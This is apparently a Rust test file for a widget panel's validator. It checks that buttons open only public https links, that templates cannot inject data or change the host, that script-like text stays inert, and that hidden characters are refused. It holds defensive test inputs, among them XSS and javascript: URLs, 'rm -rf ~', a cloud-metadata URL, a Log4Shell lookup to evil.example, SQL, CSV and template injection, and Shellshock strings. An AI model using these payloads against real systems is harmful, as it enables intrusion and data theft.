//! Input that was written to make the panel run or open something.

use super::testing::{element, problem, read, with};
use super::*;
use crate::widgets::model::{ButtonAction, Element};
use crate::widgets::source::UrlError;

#[test]
fn a_button_never_opens_anything_but_https() {
    let links = [
        ("http://example.com/", UrlError::NotHttps),
        ("HTTP://example.com/", UrlError::NotHttps),
        ("javascript:alert(1)", UrlError::NotHttps),
        ("JaVaScRiPt:alert(1)", UrlError::NotHttps),
        (
            "data:text/html,<script>alert(1)</script>",
            UrlError::NotHttps,
        ),
        ("file:///C:/Windows/System32/calc.exe", UrlError::NotHttps),
        ("C:\\\\Windows\\\\System32\\\\calc.exe", UrlError::NotHttps),
        ("\\\\\\\\server\\\\share\\\\run.bat", UrlError::NotHttps),
        ("calc.exe", UrlError::NotHttps),
        ("cmd /c calc", UrlError::NotHttps),
        ("ms-settings:privacy", UrlError::NotHttps),
        ("shell:startup", UrlError::NotHttps),
        ("search-ms:query=x", UrlError::NotHttps),
        ("mailto:someone@example.com", UrlError::NotHttps),
        ("ftp://example.com/x", UrlError::NotHttps),
        ("//example.com/x", UrlError::NotHttps),
        ("www.example.com", UrlError::NotHttps),
        (" https://example.com/", UrlError::NotHttps),
        ("https://localhost/", UrlError::Local),
        ("https://127.0.0.1:8080/admin", UrlError::Local),
        ("https://10.0.0.1/", UrlError::Local),
        ("https://169.254.169.254/latest/meta-data", UrlError::Local),
        ("https://[fe80::1]/", UrlError::Local),
        ("https://user:pw@example.com/", UrlError::Credentials),
        ("https://example.com@evil.example/", UrlError::Credentials),
    ];
    for (link, error) in links {
        let text = element(&format!(
            r#"{{"type":"button","label":"Go","open":"{link}"}}"#
        ));
        assert_eq!(
            problem(&text),
            ("elements[0].open".to_owned(), Reason::Url(error)),
            "{link}"
        );
    }
}

#[test]
fn a_link_takes_parameters_but_never_data() {
    let fetched = element(r#"{"type":"button","label":"Go","open":"{{html_url}}"}"#);
    assert_eq!(
        problem(&fetched),
        (
            "elements[0].open".to_owned(),
            Reason::Template(crate::widgets::template::TemplateError::DataHere)
        )
    );
    let mixed = element(r#"{"type":"button","label":"Go","open":"https://example.com/{{next}}"}"#);
    assert!(matches!(problem(&mixed).1, Reason::Template(_)));

    // A parameter is escaped, so it cannot change the scheme or the server.
    for value in [
        "javascript:alert(1)",
        "http://evil.example/",
        "//evil.example",
    ] {
        let whole = format!(
            r#"{{"id":"w","title":"T","params":{{"link":"{value}"}},
                "elements":[{{"type":"button","label":"Go","open":"{{{{param.link}}}}"}}]}}"#
        );
        assert_eq!(
            problem(&whole),
            (
                "elements[0].open".to_owned(),
                Reason::Url(UrlError::NotHttps)
            ),
            "{value}"
        );
        let part = format!(
            r#"{{"id":"w","title":"T","params":{{"link":"{value}"}},
                "elements":[{{"type":"button","label":"Go",
                              "open":"https://example.com/{{{{param.link}}}}"}}]}}"#
        );
        let widget = read(&part).unwrap();
        let [Element::Button(button)] = widget.elements.as_slice() else {
            panic!("a button expected");
        };
        let ButtonAction::Open(link) = &button.action else {
            panic!("a link expected");
        };
        assert_eq!(link.host(), "example.com", "{value}");
    }
}

#[test]
fn script_like_text_stays_text() {
    let scripts = [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "'; DROP TABLE widgets; --",
        "$(rm -rf ~)",
        "`calc.exe`",
        "${jndi:ldap://evil.example/a}",
        "%s%s%s%n",
        "=cmd|' /C calc'!A0",
        "() { :; }; echo",
    ];
    for script in scripts {
        let text = with(&format!(r#""title":"{script}""#));
        let widget = read(&text).unwrap();
        let rendered = widget.title.render(None, Lang::En);
        assert_eq!(rendered.text, script);
        assert!(!rendered.missing);
        assert!(!widget.title.uses_data());
    }
    // Template syntax that is not the one small form is refused.
    for script in [
        "{{constructor.constructor('alert(1)')()}}",
        "{{7*7}}",
        "{{#each items}}x{{/each}}",
        "{{> partial}}",
        "{{a | exec:calc}}",
        "{% include 'x' %}{{",
    ] {
        let text = element(&format!(r#"{{"type":"text","text":"{script}"}}"#));
        let (path, reason) = problem(&text);
        assert_eq!(path, "elements[0].text", "{script}");
        assert!(
            matches!(reason, Reason::Template(_)),
            "{script}: {reason:?}"
        );
    }
    // A name that means something elsewhere is only a name to look up.
    let text = element(r#"{"type":"text","text":"{{__proto__.constructor}}"}"#);
    let widget = read(&text).unwrap();
    let [Element::Text(block)] = widget.elements.as_slice() else {
        panic!("a text expected");
    };
    let data = crate::json::parse(r#"{"a":1}"#).unwrap();
    assert!(block.text.render(Some(&data), Lang::En).missing);
}

#[test]
fn hidden_and_reordering_characters_are_refused_in_text() {
    let characters = [
        "\\u0000", "\\u0007", "\\u001b", "\\n", "\\r", "\\t", "\\u007f", "\\u0085", "\\u200b",
        "\\u200e", "\\u202a", "\\u202e", "\\u2066", "\\u2069", "\\ufeff", "\\u2028",
    ];
    for character in characters {
        let cases = [
            (with(&format!(r#""title":"a{character}b""#)), "title"),
            (
                element(&format!(r#"{{"type":"text","text":"a{character}b"}}"#)),
                "elements[0].text",
            ),
            (
                element(&format!(
                    r#"{{"type":"button","action":"a","label":"a{character}b"}}"#
                )),
                "elements[0].label",
            ),
        ];
        for (text, path) in cases {
            assert_eq!(
                problem(&text),
                (path.to_owned(), Reason::Characters),
                "{character}"
            );
        }
    }
}

#[test]
fn an_unknown_field_name_is_made_safe_to_repeat() {
    let long = "k".repeat(500);
    let (path, reason) = problem(&with(&format!(r#""{long}":1"#)));
    assert_eq!(reason, Reason::Unknown);
    assert_eq!(path.chars().count(), 32);

    let (path, _) = problem(&with(r#""a\u0000\u202e\nb":1"#));
    assert_eq!(path, "a???b");
    let (path, _) = problem(&with(r#""a.b":1"#));
    assert_eq!(path, "a?b");
    let (path, _) = problem(&element(r#"{"type":"text","text":"x","<script>":1}"#));
    assert_eq!(path, "elements[0].<script>");
}

#[test]
fn a_problem_never_repeats_the_content_of_the_file() {
    let secret = "hunter2-secret-value";
    let texts = [
        with(&format!(r#""title":"{secret}\u0000""#)),
        with(&format!(r#""accent":"{secret}""#)),
        with(&format!(r#""params":{{"a":"{secret}\u0000"}}"#)),
        element(&format!(
            r#"{{"type":"button","label":"x","open":"{secret}"}}"#
        )),
        element(&format!(
            r#"{{"type":"button","label":"x","action":"{secret}!"}}"#
        )),
        format!(r#"{{"id":"{secret}!","title":"T","elements":[]}}"#),
    ];
    for text in texts {
        let problem = read(&text).unwrap_err();
        for lang in Lang::ALL {
            assert!(!problem.sentence(lang).contains(secret), "{text}");
        }
    }
}
